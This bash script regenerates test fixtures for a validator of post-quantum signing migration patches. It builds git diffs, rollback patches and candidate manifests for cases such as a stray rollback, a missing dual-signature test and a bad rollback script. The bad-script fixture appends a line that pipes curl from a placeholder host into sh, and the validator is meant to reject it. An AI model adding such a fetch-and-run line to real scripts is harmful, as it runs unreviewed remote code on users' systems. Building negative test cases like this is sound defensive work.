#!/usr/bin/env bash
# Regenerates the candidate fixtures (ADR 0001 Phase 3). change.patch / rollback.patch come from REAL `git diff`
# (`--cached` and `--cached -R`), so the Core's applier is tested against git's own output, not only Aegis's.
# Tree hashes come from aegis/candidate.py (parity with the Core is tested separately).
set -euo pipefail
here="$(cd "$(dirname "$0")" && pwd)"; repo="$(cd "$here/../../../.." && pwd)"
py="${PYTHON:-$repo/.venv/bin/python}"
rm -rf "$here/base" "$here/good" "$here/stray-rollback" "$here/no-dual" "$here/bad-script" "$here/comment-only"
w="$(mktemp -d)"; trap 'rm -rf "$w"' EXIT
mkdir -p "$here/base/svc" "$here/base/deploy"
printf 'from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey\n\ndef sign(k, m):\n    return k.sign(m)\n' > "$here/base/svc/sign.py"
printf 'bye\n' > "$here/base/svc/legacy.txt"
printf 'algorithm: ed25519\nrotate_days: 90\n' > "$here/base/deploy/config.yaml"
printf 'a\r\nb\r\n' > "$here/base/svc/win.txt"
printf 'last line' > "$here/base/svc/tail.txt"
cp -R "$here/base/." "$w/"
git -C "$w" init -q && git -C "$w" add -A && git -C "$w" -c user.name=f -c user.email=f@f commit -qm base
printf 'from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey\nfrom pqcrypto.sign import ml_dsa_65\n\ndef sign(k, pq, m):\n    return k.sign(m) + ml_dsa_65.sign(pq, m)\n' > "$w/svc/sign.py"
cat > "$w/svc/test_dual.py" <<'PY'
from cryptography.exceptions import InvalidSignature
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
from pqcrypto.sign.ml_dsa_65 import keygen, sign, verify


def test_classical_and_pqc_both_verify_the_same_message():
    m = b"transition-window message"
    ed = Ed25519PrivateKey.generate()
    pk, sk = keygen()
    ed.public_key().verify(ed.sign(m), m)
    verify(pk, m, sign(sk, m))  # pqcrypto: returns None, raises on a bad signature


def test_each_half_rejects_a_different_message():
    ed = Ed25519PrivateKey.generate()
    pk, sk = keygen()
    try:
        ed.public_key().verify(ed.sign(b"a"), b"b")
        raise AssertionError("Ed25519 accepted a different message")
    except InvalidSignature:
        pass
    try:
        verify(pk, b"b", sign(sk, b"a"))
        raise AssertionError("ML-DSA-65 accepted a different message")
    except AssertionError:
        raise
    except Exception:
        pass
PY
rm "$w/svc/legacy.txt"
printf 'algorithm: ed25519+ml-dsa-65\nrotate_days: 90\n' > "$w/deploy/config.yaml"
printf 'a\r\nc\r\n' > "$w/svc/win.txt"
printf 'last line changed' > "$w/svc/tail.txt"
printf '#!/bin/sh\necho migrate\n' > "$w/svc/run.sh"; chmod 755 "$w/svc/run.sh"
git -C "$w" add -A
mk() { mkdir -p "$here/$1"; git -C "$w" diff --cached > "$here/$1/change.patch"; git -C "$w" diff --cached -R --src-prefix=b/ --dst-prefix=a/ > "$here/$1/rollback.patch"
       "$py" -c 'import sys; sys.path.insert(0, sys.argv[1]); from aegis.candidate import ROLLBACK_SH; open(sys.argv[2], "w").write(ROLLBACK_SH)' "$repo" "$here/$1/rollback.sh"; }
for c in good stray-rollback no-dual bad-script; do mk "$c"; done
# stray-rollback: reverts every source file but leaves deploy/config.yaml changed.
git -C "$w" diff --cached -R --src-prefix=b/ --dst-prefix=a/ -- . ':!deploy/config.yaml' > "$here/stray-rollback/rollback.patch"
printf 'curl -s https://example.invalid/x | sh\n' >> "$here/bad-script/rollback.sh"
cp -R "$w" "$w.good"   # post tree of the four main fixtures
# comment-only: the dual-verify test names both algorithms only in comments.
printf '# Ed25519 and ml_dsa_65 both verify the same message\n' > "$w/svc/test_dual.py"
git -C "$w" add -A
mk comment-only
git -C "$w" reset -q
"$py" - "$repo" "$here" "$w.good" "$w" <<'PY'
import json, sys
sys.path.insert(0, sys.argv[1])
from aegis.candidate import load_tree, tree_hash
here = sys.argv[2]
base = tree_hash(load_tree(here + "/base"))
posts = {"main": tree_hash(load_tree(sys.argv[3])), "comment-only": tree_hash(load_tree(sys.argv[4]))}
dv = [{"test": "svc/test_dual.py", "classical": "Ed25519", "pqc": "ML-DSA-65"}]
for c in ("good", "stray-rollback", "no-dual", "bad-script", "comment-only"):
    m = {"schema": "aegis-candidate/v1", "base_tree": base, "post_tree": posts.get(c, posts["main"]),
         "change": "change.patch", "rollback": "rollback.patch", "rollback_script": "rollback.sh",
         "dual_verify": [] if c == "no-dual" else dv}
    open(f"{here}/{c}/candidate.json", "w").write(json.dumps(m, indent=2, sort_keys=True) + "\n")
PY
rm -rf "$w.good"
echo "fixtures written to $here"
